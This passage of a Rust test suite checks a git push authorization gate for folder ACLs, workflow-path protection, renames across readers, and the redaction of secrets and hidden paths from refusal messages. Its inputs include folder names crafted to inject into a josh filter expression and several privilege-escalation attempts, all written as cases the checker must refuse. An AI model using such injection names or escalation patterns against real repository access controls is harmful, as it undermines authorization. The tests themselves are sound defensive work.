            one(".github/workflows/ci.yml", Unauthorized)
        );
        assert_eq!(
            check(
                &f,
                "bob",
                vec![commit(vec![
                    del(".github/workflows/ci.yml", "old"),
                    add_text(".github/README.md", "readme"),
                ])]
            ),
            one(".github/workflows/ci.yml", Unauthorized)
        );

        // A folder administrator is still not a repository super-admin.
        assert_eq!(
            check(
                &f,
                "alice",
                vec![commit(vec![add_text(
                    ".github/workflows/ci.yml",
                    "workflow",
                )])]
            ),
            one(".github/workflows/ci.yml", Unauthorized)
        );
        for path in [
            ".GITHUB/Workflows/ci.yml",
            ".github/workflows",
            ".github/workflows/ci.yml",
        ] {
            assert_eq!(
                check(&f, "bob", vec![commit(vec![add_text(path, "workflow")])]),
                one(path, Unauthorized)
            );
        }

        // Repository admins pass this authorization gate, while ordinary format checks remain.
        assert!(check(
            &f,
            "antoine",
            vec![commit(vec![add_text(
                ".github/workflows/ci.yml",
                "workflow",
            )])]
        )
        .is_empty());
        let mut symlink = add_text(".github/workflows/ci.yml", "workflow");
        symlink.new.as_mut().unwrap().mode = MODE_SYMLINK;
        assert_eq!(
            check(&f, "antoine", vec![commit(vec![symlink])]),
            one(".github/workflows/ci.yml", Format)
        );
        let mut shadowed = f.paths.clone();
        shadowed.push(".github/workflows".into());
        let shadowed = Fx {
            rights: f.rights.clone(),
            acl: f.acl.clone(),
            paths: shadowed,
        };
        assert_eq!(
            check(
                &shadowed,
                "antoine",
                vec![commit(vec![add_text(
                    ".github/workflows/new.yml",
                    "workflow",
                )])]
            ),
            one(".github/workflows/new.yml", Unauthorized)
        );
        // Deleting the shadowing file and adding a workflow in the same commit succeeds.
        assert!(check(
            &shadowed,
            "antoine",
            vec![commit(vec![
                del(".github/workflows", "old"),
                add_text(".github/workflows/new.yml", "workflow"),
            ])]
        )
        .is_empty());

        // A neighboring path retains its ordinary folder ACL.
        assert!(check(
            &f,
            "bob",
            vec![commit(vec![add_text(".github/README.md", "readme",)])]
        )
        .is_empty());

        // Non-workflow file-to-directory swaps remain allowed (deletions precede conflicts in replay).
        let mut swap_paths = f.paths.clone();
        swap_paths.push("dev/item".into());
        let swap_fx = Fx {
            rights: f.rights.clone(),
            acl: f.acl.clone(),
            paths: swap_paths,
        };
        assert!(check(
            &swap_fx,
            "bob",
            vec![commit(vec![
                del("dev/item", "old"),
                add_text("dev/item/file.md", "new"),
            ])]
        )
        .is_empty());

        // On side branches, non-admins receive the exact same ref-level refusal whether a workflow
        // path is hidden or absent, preventing an existence oracle.
        let hidden_ctx = PushContext {
            user: "bob",
            base: &f.acl,
            base_rights: &f.rights,
            upstream_paths: &f.paths,
            max_file_bytes: 1024,
        };
        let visible_without_workflow: BTreeSet<&str> = f
            .paths
            .iter()
            .map(String::as_str)
            .filter(|p| !p.starts_with(".github/workflows/"))
            .collect();
        let hidden_res = check_branch_push(
            &hidden_ctx,
            &[commit(vec![add_text(".github/workflows/ci.yml", "wf")])],
            "refs/heads/topic",
            &f.paths,
            &visible_without_workflow,
        );
        let missing_res = check_branch_push(
            &hidden_ctx,
            &[commit(vec![add_text(".github/workflows/new.yml", "wf")])],
            "refs/heads/topic",
            &f.paths,
            &visible_without_workflow,
        );
        assert_eq!(
            hidden_res,
            vec![Refusal::new("refs/heads/topic", Unauthorized)]
        );
        assert_eq!(missing_res, hidden_res);
    }

    #[test]
    fn moves() {
        let f = fx();
        // X01: rename within the same folder.
        assert!(check(
            &f,
            "bob",
            vec![commit(vec![
                del("dev/notes.md", "a"),
                add("dev/notes-v2.md", "a")
            ])]
        )
        .is_empty());
        // X02, X03: unauthorized on one side.
        assert_eq!(
            check(
                &f,
                "bob",
                vec![commit(vec![
                    del("dev/notes.md", "a"),
                    add("rh/notes.md", "a")
                ])]
            ),
            one("rh/notes.md", Unauthorized)
        );
        assert_eq!(
            check(
                &f,
                "bob",
                vec![commit(vec![
                    del("rh/politique-rh.md", "a"),
                    add("dev/politique-rh.md", "a")
                ])]
            ),
            one("rh/politique-rh.md", Unauthorized)
        );
        // X04: rename-only into a closed folder, accepted.
        assert!(check(
            &f,
            "carole",
            vec![commit(vec![
                del("rh/note-interne.md", "a"),
                add("rh/direction/note-interne.md", "a")
            ])]
        )
        .is_empty());
        // X05: rename with modification.
        assert_eq!(
            check(
                &f,
                "carole",
                vec![commit(vec![
                    del("rh/note-interne.md", "a"),
                    add("rh/direction/note-interne.md", "b")
                ])]
            ),
            one("rh/direction/note-interne.md", DifferentReaders)
        );
        // X06: move into a more open folder.
        assert_eq!(
            check(
                &f,
                "carole",
                vec![commit(vec![
                    del("rh/direction/grille-salaires.md", "a"),
                    add("rh/grille-salaires.md", "a")
                ])]
            ),
            one("rh/direction/grille-salaires.md", DifferentReaders)
        );
        // Two destinations with different readers.
        assert_eq!(
            check(
                &f,
                "carole",
                vec![commit(vec![
                    del("rh/note-interne.md", "a"),
                    add("rh/direction/note-interne.md", "a"),
                    del("rh/politique-rh.md", "b"),
                    add("rh/direction/annonce-publique/politique-rh.md", "b"),
                ])]
            ),
            one(
                "rh/direction/annonce-publique/politique-rh.md",
                DifferentReaders
            )
        );
    }

    #[test]
    fn exact_rename_pairing() {
        let ch = vec![
            del("a/x.md", "1"),
            del("a/y.md", "1"),
            add("b/y.md", "1"),
            add("b/x.md", "1"),
        ];
        assert_eq!(
            exact_renames(&ch).unwrap(),
            vec![
                ("a/x.md".to_string(), "b/x.md".to_string()),
                ("a/y.md".to_string(), "b/y.md".to_string())
            ]
        );
        assert!(exact_renames(&[del("a", "1"), add("b", "2")]).is_none());
        assert!(exact_renames(&[modify("a")]).is_none());
    }

    #[test]
    fn visible_scope_readers_match_push_readers() {
        let f = fx();
        let users = universe(&f.acl);
        for path in &f.paths {
            let dir = parent_dir(path);
            assert_eq!(
                scope_readers(&f.acl, dir, Some(base_name(path))),
                readers(&f.acl, &users, path),
                "{path}"
            );
            let new = if dir.is_empty() {
                "new".into()
            } else {
                format!("{dir}/new")
            };
            assert_eq!(
                scope_readers(&f.acl, dir, None),
                readers(&f.acl, &users, &new),
                "{dir}"
            );
        }
    }

    #[test]
    fn readers_and_subset() {
        let f = fx();
        let u = universe(&f.acl);
        assert_eq!(readers(&f.acl, &u, "dev/notes.md"), Readers::All);
        assert_eq!(
            readers(&f.acl, &u, "rh/direction/x.md"),
            // The repository admins (antoine, etienne) are not readers of a closed folder.
            Readers::Only(["carole"].map(String::from).into())
        );
        assert!(readers_subset(&f.acl, "rh/direction/x.md", "rh/x.md"));
        assert!(!readers_subset(&f.acl, "rh/x.md", "rh/direction/x.md"));
    }

    #[test]
    fn at_most_twenty_lines() {
        let r: Vec<Refusal> = (0..25)
            .map(|i| Refusal::new(format!("f{i:02}"), Unauthorized))
            .collect();
        let l = render_refusals(&r);
        assert_eq!(l.len(), 21);
        assert_eq!(l[20], "git-acl: … and 5 more");
    }

    /// SEC-14: a `.permissions` in a folder that the josh filter cannot express, or moving a
    /// file with an exotic name across different readers, is refused.
    #[test]
    fn control_characters_in_names_are_refused() {
        let f = fx();
        assert_eq!(
            check(&f, "bob", vec![commit(vec![add("dev/x\ny.md", "x")])]),
            one("dev/x?y.md", Format)
        );
    }

    #[test]
    fn exotic_folder_names_are_refused() {
        let f = fx();
        for p in [
            "dev/\u{00e0} review/.permissions",
            "dev/a]:[::rh/.permissions",
            "dev/name with space/.permissions",
        ] {
            assert_eq!(
                check(&f, "alice", vec![commit(vec![add(p, "x")])]),
                one(p, Format),
                "{p}"
            );
        }
        // An ordinary file with an exotic name is still accepted where created.
        assert!(check(
            &f,
            "bob",
            vec![commit(vec![add("dev/name with space.md", "e")])]
        )
        .is_empty());
        // Moving it to a folder with different readers is refused.
        let mv = vec![commit(vec![
            del("rh/x y.md", "e"),
            add("rh/direction/x y.md", "e"),
        ])];
        assert_eq!(check(&f, "carole", mv), one("rh/direction/x y.md", Format));
        // Same move with an ordinary name: accepted (into a more restricted folder).
        let mv = vec![commit(vec![
            del("rh/xy.md", "e"),
            add("rh/direction/xy.md", "e"),
        ])];
        assert!(check(&f, "carole", mv).is_empty());
    }

    #[test]
    fn may_write_somewhere() {
        let f = fx();
        for u in ["alice", "bob", "carole", "antoine", "claire"] {
            assert!(f.acl.may_write_somewhere(u), "{u}");
        }
        for u in ["julien", "zoe", ""] {
            assert!(!f.acl.may_write_somewhere(u), "{u}");
        }
    }

    #[test]
    fn upstream_failures_are_classified_in_order() {
        use UpstreamFailure::*;
        let c = classify_upstream_failure;
        // 1. tip moved: always a conflict.
        assert_eq!(c("remote: Permission denied", true), Conflict);
        // 2. permissions.
        for s in [
            "remote: Write access to repository not granted: the token is read-only",
            "remote: Permission to o/r.git denied to bot.",
            "fatal: Authentication failed for 'https://x'",
            "remote: Invalid username or password.",
            "Bad credentials",
            "Resource not accessible by integration",
            "error: RPC failed; The requested URL returned error: 403",
            "The requested URL returned error: 401",
            "ERROR: Permission denied (publickey)",
        ] {
            assert_eq!(c(s, false), Denied, "{s}");
        }
        // 3. conflicts.
        for s in [
            " ! [rejected] main -> main (non-fast-forward)",
            " ! [rejected] main -> main (fetch first)",
            " ! [rejected] (stale info)",
            "error: cannot lock ref 'refs/heads/main'",
        ] {
            assert_eq!(c(s, false), Conflict, "{s}");
        }
        // 4. upstream rules.
        for s in [
            "remote: error: GH006: Protected branch update failed",
            "remote: error: GH013: Repository rule violations found",
            "refusing to allow a GitHub App to create or update workflow",
            " ! [remote rejected] main -> main (pre-receive hook declined)",
            " ! [remote rejected] main (push declined due to policy)",
        ] {
            assert_eq!(c(s, false), Rejected, "{s}");
        }
        // A permissions denial wins over a conflict mentioned later.
        assert_eq!(c("permission denied\nnon-fast-forward", false), Denied);
        // 5. otherwise.
        assert_eq!(c("error: RPC failed; HTTP 500", false), Unknown);
        assert_eq!(c("", false), Unknown);
        // "permission to" without "denied" on the same line: not a permissions denial.
        assert_eq!(c("permission to push\nwas denied", false), Unknown);
    }

    #[test]
    fn upstream_failure_texts() {
        use UpstreamFailure::*;
        assert_eq!(
            Code::FastForward.explanation(),
            "run gfct sync and push again (shallow clone: git pull --rebase)"
        );
        assert_eq!(
            Code::Merge.explanation(),
            "redo your work with git pull --rebase"
        );
        assert_eq!(
            MAIN_MOVED,
            "main changed during the push: run gfct sync and push again (shallow clone: git pull --rebase)"
        );
        assert_eq!(Conflict.explanation(), MAIN_MOVED);
        assert_eq!(Denied.explanation(), UPSTREAM_DENIED);
        assert_eq!(Rejected.explanation(), UPSTREAM_REJECTED);
        assert_eq!(
            Unknown.explanation(),
            "the upstream repository did not accept the push: try again, then contact the administrator if the failure persists"
        );
        assert_eq!(
            [Conflict, Denied, Rejected, Unknown].map(|f| f.cause()),
            ["conflict", "permissions", "rejected", "unknown"]
        );
        for f in [Denied, Rejected, Unknown] {
            assert!(!f.explanation().contains("pull --rebase"), "{f:?}");
        }
    }

    #[test]
    fn upstream_refusal_line_never_carries_git_output() {
        let r5 = "remote: Write access to repository not granted: SECRET-X\n\
                  To http://svc:token@josh/r.git\n ! [remote rejected] main (pre-receive hook declined)";
        for (stderr, moved) in [
            (r5, false),
            (" ! [rejected] main -> main (fetch first)", false),
            (
                "remote: error: GH006: Protected branch update failed for SECRET-X",
                false,
            ),
            ("fatal: early EOF SECRET-X", false),
            ("remote: Permission denied SECRET-X", true),
        ] {
            let f = classify_upstream_failure(stderr, moved);
            let line = Refusal::with("refs/heads/main", Code::Upstream, f.explanation()).line();
            assert!(
                line.starts_with("git-acl: denied: refs/heads/main: upstream: "),
                "{line}"
            );
            assert!(
                !line.contains("SECRET") && !line.contains("remote") && !line.contains("token")
            );
        }
        assert_eq!(
            classify_upstream_failure(r5, false),
            UpstreamFailure::Denied
        );
        assert!(!UpstreamFailure::Denied
            .explanation()
            .contains("pull --rebase"));
    }

    #[test]
    fn side_policy_changes_are_opaque_even_for_admins_and_never_advance_rights() {
        let f = fx();
        let visible = f.paths.iter().map(String::as_str).collect();
        for user in ["antoine", "bob"] {
            let ctx = PushContext {
                user,
                base: &f.acl,
                base_rights: &f.rights,
                upstream_paths: &f.paths,
                max_file_bytes: u64::MAX,
            };
            for change in [
                add_text("private/.permissions", "version: 2\ngrants:\n  bob: admin"),
                modify_text(".permissions", "invalid"),
                del("dev/.permissions", "old"),
                add_text(".org/other", "private"),
                del(".org/groups/dev.yaml", "old"),
            ] {
                let commits = [
                    commit(vec![change]),
                    commit(vec![add("private/new", "new")]),
                ];
                let denied =
                    check_branch_push(&ctx, &commits, "refs/heads/topic", &f.paths, &visible);
                assert_eq!(render_refusals(&denied), ["git-acl: denied: refs/heads/topic: branch: policy files can only be changed on the default branch"]);
            }
        }
    }

    #[test]
    fn branch_history_masks_and_hidden_main_paths_stay_protected() {
        let f = fx();
        let ctx = PushContext {
            user: "bob",
            base: &f.acl,
            base_rights: &f.rights,
            upstream_paths: &f.paths,
            max_file_bytes: u64::MAX,
        };
        for path in ["dev/notes.md", "users/alice/notes.md"] {
            let denied = check_branch_push(
                &ctx,
                &[commit(vec![modify(path)])],
                "refs/heads/topic",
                &f.paths,
                &BTreeSet::new(),
            );
            assert_eq!(
                denied,
                [Refusal::new("refs/heads/topic", Code::Unauthorized)]
            );
        }
    }

    #[test]
    fn sequential_self_revocation_in_c1_blocks_c2_writes() {
        let f = fx();
        // C1: alice (admin on dev/) removes herself and @dev from dev/.permissions.
        let revoke = "version: 2\ninherit: false\ngrants:\n  etienne: admin\n  bob: write\n";
        assert_eq!(
            check(
                &f,
                "alice",
                vec![
                    commit(vec![modify_text("dev/.permissions", revoke)]),
                    commit(vec![modify("dev/notes.md")]),
                ]
            ),
            one("dev/notes.md", Unauthorized)
        );
        // C2 trying to re-edit dev/.permissions after self-revocation is also refused.
        let restore = "version: 2\ninherit: true\ngrants:\n  \"@dev\": write\n  alice: admin\n";
        assert_eq!(
            check(
                &f,
                "alice",
                vec![
                    commit(vec![modify_text("dev/.permissions", revoke)]),
                    commit(vec![modify_text("dev/.permissions", restore)]),
                ]
            ),
            one("dev/.permissions", Unauthorized)
        );
        // Downgrading self to read-only (with inherit: true) also blocks C2 writes.
        let read_only = "version: 2\ninherit: true\ngrants:\n  bob: write\n";
        assert_eq!(
            check(
                &f,
                "alice",
                vec![
                    commit(vec![modify_text("dev/.permissions", read_only)]),
                    commit(vec![add("dev/new.md", "x")]),
                ]
            ),
            one("dev/new.md", Unauthorized)
        );
    }

    #[test]
    fn sequential_closed_subfolder_in_c1_blocks_c2_writes() {
        let f = fx();
        // C1: alice closes dev/closed/ to everyone except etienne.
        let closed = "version: 2\ninherit: false\ngrants:\n  etienne: admin\n";
        assert_eq!(
            check(
                &f,
                "alice",
                vec![
                    commit(vec![add_text("dev/closed/.permissions", closed)]),
                    commit(vec![add("dev/closed/secret.md", "x")]),
                ]
            ),
            one("dev/closed/secret.md", Unauthorized)
        );
        // Even creating a file colliding with the newly closed folder name is refused.
        assert_eq!(
            check(
                &f,
                "alice",
                vec![
                    commit(vec![add_text("dev/closed/.permissions", closed)]),
                    commit(vec![add("dev/closed", "x")]),
                ]
            ),
            one("dev/closed", Unauthorized)
        );
    }

    #[test]
    fn sequential_repo_admin_self_demotion_in_c1_blocks_c2_org_edits() {
        let mut rights = rights();
        rights.remove(".org/users.yaml");
        rights.insert(".org/identities.yaml".into(), identities_yaml(""));
        let mut all_paths = paths();
        all_paths.retain(|p| p != ".org/users.yaml");
        all_paths.push(".org/identities.yaml".into());
        let id_fx = Fx {
            acl: Acl::from_files(rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap(),
            rights,
            paths: all_paths,
        };
        // C1: antoine removes himself from root .permissions while keeping etienne as admin.
        let demote = "version: 2\ngrants:\n  \"@all\": read\n  etienne: admin\n";
        let updated_dir = identities_yaml("  agent-ci:\n    type: service\n    sub: mch_1\n");
        assert_eq!(
            check(
                &id_fx,
                "antoine",
                vec![
                    commit(vec![modify_text(".permissions", demote)]),
                    commit(vec![modify_text(".org/identities.yaml", &updated_dir)]),
                ]
            ),
            one(".org/identities.yaml", Unauthorized)
        );
    }

    #[test]
    fn sequential_create_private_subfolder_keeping_access_allows_c2_write() {
        let f = fx();
        let private_admin = "version: 2\ninherit: false\ngrants:\n  alice: admin\n";
        assert!(check(
            &f,
            "alice",
            vec![
                commit(vec![add_text("dev/private/.permissions", private_admin)]),
                commit(vec![add("dev/private/notes.md", "x")]),
            ]
        )
        .is_empty());

        let private_write =
            "version: 2\ninherit: false\ngrants:\n  etienne: admin\n  alice: write\n";
        assert!(check(
            &f,
            "alice",
            vec![
                commit(vec![add_text("dev/team/.permissions", private_write)]),
                commit(vec![add("dev/team/notes.md", "x")]),
            ]
        )
        .is_empty());
        // Keeping only write (not admin) still blocks C2 from modifying dev/team/.permissions.
        assert_eq!(
            check(
                &f,
                "alice",
                vec![
                    commit(vec![add_text("dev/team/.permissions", private_write)]),
                    commit(vec![modify_text("dev/team/.permissions", private_admin)]),
                ]
            ),
            one("dev/team/.permissions", Unauthorized)
        );
    }

    #[test]
    fn sequential_unauthorized_elevation_never_advances_acl_across_commits() {
        let f = fx();
        // Valid-YAML unauthorized elevation in C1, followed by an authorized C2, must STILL not
        // advance current_acl for C3 (M11).
        let valid_elev = "version: 2\ninherit: true\ngrants:\n  \"@all\": read\n  \"@rh\": write\n  \"@rh-directors\": admin\n  claire: admin\n";
        let private = "version: 2\ninherit: false\ngrants:\n  claire: admin\n";
        assert_eq!(
            check(
                &f,
                "claire",
                vec![
                    commit(vec![modify_text("rh/.permissions", valid_elev)]),
                    commit(vec![modify("rh/note-interne.md")]),
                    commit(vec![add_text("rh/prive/.permissions", private)]),
                ]
            ),
            vec![
                ("rh/.permissions".to_string(), Unauthorized),
                ("rh/prive/.permissions".to_string(), Unauthorized),
            ]
        );
    }

    #[test]
    fn sequential_hidden_at_base_remains_unwritable_after_c1_group_edit() {
        let f = fx();
        // antoine is a repo admin but cannot see rh/direction/ at base H.
        assert_eq!(f.acl.dir_role("antoine", "rh/direction"), None);
        let add_self = "version: 1\nmembers:\n  - carole\n  - antoine\n";
        assert_eq!(
            check(
                &f,
                "antoine",
                vec![
                    commit(vec![modify_text(".org/groups/rh-directors.yaml", add_self)]),
                    commit(vec![add("rh/direction/blind.md", "x")]),
                ]
            ),
            one("rh/direction/blind.md", Unauthorized)
        );
    }

    #[test]
    fn sequential_group_deletion_redacts_folder_closed_in_c1() {
        let mut rights = rights();
        rights.insert(
            ".org/groups/secret-ops.yaml".into(),
            "version: 1\nmembers:\n  - carole\n".into(),
        );
        let mut all_paths = paths();
        all_paths.push(".org/groups/secret-ops.yaml".into());
        let fx = Fx {
            acl: Acl::from_files(rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap(),
            rights,
            paths: all_paths,
        };
        // C1: antoine creates dev/vault/.permissions closed to himself and referencing @secret-ops.
        // C2: antoine tries to delete .org/groups/secret-ops.yaml; error must not leak dev/vault/.
        let vault = "version: 2\ninherit: false\ngrants:\n  \"@secret-ops\": admin\n";
        let r = lines(
            &fx,
            "antoine",
            vec![
                commit(vec![add_text("dev/vault/.permissions", vault)]),
                commit(vec![del(".org/groups/secret-ops.yaml", "a")]),
            ],
        );
        assert!(
            r.iter().any(|l| {
                l.contains(".org/groups/secret-ops.yaml: format:")
                    && l.contains("group \"secret-ops\" is still used by a permissions file")
            }),
            "{r:?}"
        );
        for line in &r {
            assert!(!line.contains("vault"), "{line}");
        }
    }

    #[test]
    fn unauthorized_policy_changes_do_not_leak_secondary_errors() {
        let f = fx();
        for (user, path, text) in [
            (
                "bob",
                "rh/direction/.permissions",
                "version: 2\ninherit: false\ngrants:\n  ghost: read\n",
            ),
            (
                "bob",
                "rh/direction/.permissions",
                "version: 2\ninherit: false\ngrants:\n  agent-ci: admin\n",
            ),
            (
                "bob",
                "dev/.permissions",
                "version: 2\ngrants:\n  ghost: read\n",
            ),
            ("bob", ".org/users.yaml", "version: 2\nusers: {}\n"),
        ] {
            let r = lines(&f, user, vec![commit(vec![modify_text(path, text)])]);
            assert_eq!(
                r,
                vec![format!(
                    "git-acl: denied: {path}: unauthorized: write not allowed on this path"
                )]
            );
        }
    }

    #[test]
    fn short_commit_ids_do_not_create_duplicate_fallback_refusals() {
        let f = fx();
        let r = lines(
            &f,
            "antoine",
            vec![commit(vec![modify_text(
                ".permissions",
                "version: 2\ngrants: {}\n",
            )])],
        );
        assert_eq!(r.len(), 1, "{r:?}");
        assert!(r[0].contains(NO_ADMIN), "{r:?}");
        assert!(!r.iter().any(|l| l.contains("invalid permission state")));
    }

    #[test]
    fn emptying_group_preserves_closed_folder_administration() {
        let f = fx();
        let empty = "version: 1\nmembers: []\n";
        assert_eq!(
            check(
                &f,
                "antoine",
                vec![commit(vec![modify_text(
                    ".org/groups/rh-directors.yaml",
                    empty
                )])]
            ),
            one(".org/groups/rh-directors.yaml", Format)
        );
        let refusal = lines(
            &f,
            "antoine",
            vec![commit(vec![modify_text(
                ".org/groups/rh-directors.yaml",
                empty,
            )])],
        );
        assert_eq!(refusal.len(), 1, "{refusal:?}");
        assert!(refusal[0].contains(".org/groups/rh-directors.yaml: format:"));
        assert!(
            refusal[0].contains("a folder with inherit: false would be left without any admin"),
            "{refusal:?}"
        );
        assert!(!refusal[0].contains("direction"), "{refusal:?}");
    }

    #[test]
    fn empty_admin_group_and_service_only_admin_cannot_create_a_closed_folder() {
        let mut f = fx();
        f.rights.insert(
            ".org/groups/empty.yaml".into(),
            "version: 1\nmembers: []\n".into(),
        );
        f.paths.push(".org/groups/empty.yaml".into());
        f.acl = Acl::from_files(f.rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap();

        let empty_group_push = commit(vec![add_text(
            "secret/.permissions",
            "version: 2\ninherit: false\ngrants:\n  '@empty': admin\n",
        )]);
        assert_eq!(
            check(&f, "antoine", vec![empty_group_push.clone()]),
            one("secret/.permissions", Format)
        );
        let r = lines(&f, "antoine", vec![empty_group_push]);
        assert!(r[0].contains(NO_LOCAL_ADMIN), "{r:?}");

        let bot = "  agent-ci:\n    type: service\n    owner: etienne\n    sub: mch_1\n";
        let mut svc_rights = f.rights.clone();
        svc_rights.remove(".org/users.yaml");
        svc_rights.insert(".org/identities.yaml".into(), identities_yaml(bot));
        svc_rights.insert(
            ".org/groups/bots.yaml".into(),
            "version: 1\nmembers:\n  - agent-ci\n".into(),
        );
        let mut svc_paths = f.paths.clone();
        svc_paths.retain(|p| p != ".org/users.yaml");
        svc_paths.extend([
            ".org/identities.yaml".into(),
            ".org/groups/bots.yaml".into(),
        ]);
        let svc_fx = Fx {
            acl: Acl::from_files(svc_rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap(),
            rights: svc_rights,
            paths: svc_paths,
        };
        for grants in ["  agent-ci: admin\n", "  '@bots': admin\n"] {
            let c = commit(vec![add_text(
                "secret/.permissions",
                &format!("version: 2\ninherit: false\ngrants:\n{grants}"),
            )]);
            assert_eq!(
                check(&svc_fx, "antoine", vec![c.clone()]),
                one("secret/.permissions", Format)
            );
            let msg = lines(&svc_fx, "antoine", vec![c]);
            assert!(msg[0].contains("cannot have admin"), "{msg:?}");
        }
    }

    #[test]
    fn deleting_referenced_legacy_yml_group_fails_closed_without_hidden_leak() {
        let mut vis = fx();
        vis.rights.insert(
            ".org/groups/legacy-vis.yml".into(),
            "version: 1\nmembers:\n  - bob\n".into(),
        );
        vis.rights.insert(
            "dev/.permissions".into(),
            "version: 2\ninherit: true\ngrants:\n  \"@legacy-vis\": write\n  alice: admin\n".into(),
        );
        vis.paths.push(".org/groups/legacy-vis.yml".into());
        vis.acl =
            Acl::from_files(vis.rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap();

        let vis_refusal = lines(
            &vis,
            "antoine",
            vec![commit(vec![del(".org/groups/legacy-vis.yml", "g1")])],
        );
        assert_eq!(
            check(
                &vis,
                "antoine",
                vec![commit(vec![del(".org/groups/legacy-vis.yml", "g1")])]
            ),
            one(".org/groups/legacy-vis.yml", Format)
        );
        assert!(
            vis_refusal
                .iter()
                .any(|l| l.contains("group \"legacy-vis\" is still used by dev/.permissions")),
            "{vis_refusal:?}"
        );

        // Migrating legacy .yml -> .yaml in one commit succeeds.
        assert_eq!(
            check(
                &vis,
                "antoine",
                vec![commit(vec![
                    del(".org/groups/legacy-vis.yml", "g1"),
                    add_text(
                        ".org/groups/legacy-vis.yaml",
                        "version: 1\nmembers:\n  - bob\n"
                    ),
                ])]
            ),
            vec![]
        );

        let mut hid = fx();
        hid.rights.insert(
            ".org/groups/legacy-hid.yml".into(),
            "version: 1\nmembers:\n  - carole\n".into(),
        );
        hid.rights.insert(
            "rh/direction/.permissions".into(),
            "version: 2\ninherit: false\ngrants:\n  \"@rh-directors\": admin\n  \"@legacy-hid\": read\n"
                .into(),
        );
        hid.paths.push(".org/groups/legacy-hid.yml".into());
        hid.acl =
            Acl::from_files(hid.rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap();

        let hid_refusal = lines(
            &hid,
            "antoine",
            vec![commit(vec![del(".org/groups/legacy-hid.yml", "g2")])],
        );
        assert_eq!(
            check(
                &hid,
                "antoine",
                vec![commit(vec![del(".org/groups/legacy-hid.yml", "g2")])]
            ),
            one(".org/groups/legacy-hid.yml", Format)
        );
        assert!(
            hid_refusal
                .iter()
                .any(|l| l.contains("group \"legacy-hid\" is still used by a permissions file")),
            "{hid_refusal:?}"
        );
        assert!(
            hid_refusal.iter().all(|l| !l.contains("direction")),
            "{hid_refusal:?}"
        );
    }

    #[test]
    fn org_edits_protect_visible_closed_folder_allow_atomic_handoff_and_ignore_preexisting() {
        let mut ops = fx();
        ops.rights.insert(
            ".org/groups/ops.yaml".into(),
            "version: 1\nmembers:\n  - antoine\n".into(),
        );
        ops.rights.insert(
            "ops/.permissions".into(),
            "version: 2\ninherit: false\ngrants:\n  \"@ops\": admin\n".into(),
        );
        ops.paths
            .extend([".org/groups/ops.yaml".into(), "ops/.permissions".into()]);
        ops.acl =
            Acl::from_files(ops.rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap();

        // Emptying @ops without updating ops/.permissions is refused and names the visible folder.
        let refused = lines(
            &ops,
            "antoine",
            vec![commit(vec![modify_text(
                ".org/groups/ops.yaml",
                "version: 1\nmembers: []\n",
            )])],
        );
        assert_eq!(
            check(
                &ops,
                "antoine",
                vec![commit(vec![modify_text(
                    ".org/groups/ops.yaml",
                    "version: 1\nmembers: []\n",
                )])]
            ),
            one(".org/groups/ops.yaml", Format)
        );
        assert!(
            refused.iter().any(|l| l.contains(".org/groups/ops.yaml")
                && l.contains("ops/.permissions (inherit: false) would be left without any admin")),
            "{refused:?}"
        );

        // Atomic handoff in one commit is accepted.
        let handoff = commit(vec![
            modify_text(".org/groups/ops.yaml", "version: 1\nmembers: []\n"),
            modify_text(
                "ops/.permissions",
                "version: 2\ninherit: false\ngrants:\n  etienne: admin\n",
            ),
        ]);
        assert_eq!(check(&ops, "antoine", vec![handoff]), vec![]);

        // Unrelated .org/ edits are not blocked by pre-existing adminless closed folders (juridique/).
        let base = fx();
        assert_eq!(
            check(
                &base,
                "antoine",
                vec![commit(vec![add_text(
                    ".org/groups/qa.yaml",
                    "version: 1\nmembers:\n  - alice\n",
                )])]
            ),
            vec![]
        );
    }

    #[test]
    fn multi_commit_closed_folder_creation_and_group_emptying() {
        let mut ops = fx();
        ops.rights.insert(
            ".org/groups/ops.yaml".into(),
            "version: 1\nmembers:\n  - antoine\n".into(),
        );
        ops.paths.push(".org/groups/ops.yaml".into());
        ops.acl =
            Acl::from_files(ops.rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap();

        let visible_refused = lines(
            &ops,
            "antoine",
            vec![
                commit(vec![add_text(
                    "ops/.permissions",
                    "version: 2\ninherit: false\ngrants:\n  \"@ops\": admin\n",
                )]),
                commit(vec![modify_text(
                    ".org/groups/ops.yaml",
                    "version: 1\nmembers: []\n",
                )]),
            ],
        );
        assert!(
            visible_refused
                .iter()
                .any(|l| l.contains(".org/groups/ops.yaml: format:")
                    && l.contains("ops/.permissions")),
            "{visible_refused:?}"
        );

        let hidden_refused = lines(
            &ops,
            "antoine",
            vec![
                commit(vec![add_text(
                    "dev/vault/.permissions",
                    "version: 2\ninherit: false\ngrants:\n  carole: admin\n",
                )]),
                commit(vec![modify_text(
                    ".org/groups/rh-directors.yaml",
                    "version: 1\nmembers: []\n",
                )]),
            ],
        );
        assert!(
            hidden_refused.iter().any(|l| {
                l.contains(".org/groups/rh-directors.yaml: format:")
                    && l.contains("a folder with inherit: false would be left without any admin")
            }),
            "{hidden_refused:?}"
        );
        assert!(
            hidden_refused
                .iter()
                .all(|l| !l.contains("vault") && !l.contains("direction")),
            "{hidden_refused:?}"
        );
    }

    #[test]
    fn undefined_user_in_permissions_or_group_is_refused() {
        let f = fx();
        let perm_push = commit(vec![modify_text(
            "dev/.permissions",
            "version: 2\ninherit: true\ngrants:\n  \"@dev\": write\n  alice: admin\n  ghost: read\n",
        )]);
        assert_eq!(
            check(&f, "alice", vec![perm_push.clone()]),
            one(".org/users.yaml", Format)
        );
        let perm_lines = lines(&f, "alice", vec![perm_push]);
        assert!(
            perm_lines[0].contains("/dev: \"ghost\" missing from .org/users.yaml"),
            "{perm_lines:?}"
        );

        let group_push = commit(vec![modify_text(
            ".org/groups/dev.yaml",
            "version: 1\nmembers:\n  - alice\n  - bob\n  - ghost\n",
        )]);
        assert_eq!(
            check(&f, "antoine", vec![group_push.clone()]),
            one(".org/users.yaml", Format)
        );
        let group_lines = lines(&f, "antoine", vec![group_push]);
        assert!(
            group_lines[0].contains(".org/groups/dev.yaml: \"ghost\" missing from .org/users.yaml"),
            "{group_lines:?}"
        );
    }

    #[test]
